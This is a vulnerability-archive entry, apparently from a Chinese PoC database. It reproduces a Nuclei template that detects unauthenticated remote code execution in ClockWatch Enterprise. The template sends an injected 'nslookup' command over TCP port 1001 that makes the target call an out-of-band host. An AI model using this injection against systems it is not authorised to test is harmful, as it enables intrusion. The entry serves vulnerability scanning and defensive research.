---
title: 'clockwatch-enterprise-rce: ClockWatch Enterprise - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ClockWatch Enterprise
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/network/vulnerabilities/clockwatch-enterprise-rce.yaml
biupoc_url: https://poc.biu.life/ti/smGtORdhnGpX0MUYEoYL7nldseVgW2Ie6pRItZcGcdfMq5gJtaWAoYSBKBi2WKFby78VPm73VjeonNnpOCInfRH-aa276acy1M0vZHsoITQNmlvr
references:
- https://grimmcyber.com/old-dog-same-tricks/
- https://s4e.io/tools/clockwatch-enterprise-remote-code-execution
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/clockwatch-enterprise-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/clockwatch-enterprise-rce.yaml
---

# clockwatch-enterprise-rce: ClockWatch Enterprise - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/smGtORdhnGpX0MUYEoYL7nldseVgW2Ie6pRItZcGcdfMq5gJtaWAoYSBKBi2WKFby78VPm73VjeonNnpOCInfRH-aa276acy1M0vZHsoITQNmlvr) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ClockWatch Enterprise
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ClockWatch Enterprise is susceptible to remote code execution.

## PoC

```yaml
id: clockwatch-enterprise-rce

info:
  name: ClockWatch Enterprise - Remote Code Execution
  author: gy741
  severity: critical
  description: |
    ClockWatch Enterprise is susceptible to remote code execution.
  reference:
    - https://blog.grimm-co.com/2021/07/old-dog-same-tricks.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
  tags: clockwatch,rce,network,tcp,vuln

tcp:
  - inputs:
      - data: "C+nslookup {{interactsh-url}}"

    host:
      - "{{Hostname}}"
    port: 1001

    matchers-condition: and
    matchers:

      - type: word
        part: interactsh_protocol
        words:
          - "dns"

      - type: word
        words:
          - "OK-C"
# digest: 4a0a00473045022100be644e4cc2c4aa72a3f138100895511b534ee39a52921b11b7c76bc7f2571bf902204925e2e61e28ff7804871880ee46e0f409fdae66b2b6738f0adc460394826b70:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_clockwatch-enterprise-rce-clockwatch-enterprise-remote-code-execution.yaml`](../../pocs/2025/2025_clockwatch-enterprise-rce-clockwatch-enterprise-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/network/vulnerabilities/clockwatch-enterprise-rce.yaml
- https://grimmcyber.com/old-dog-same-tricks/
- https://s4e.io/tools/clockwatch-enterprise-remote-code-execution
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/clockwatch-enterprise-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/clockwatch-enterprise-rce.yaml
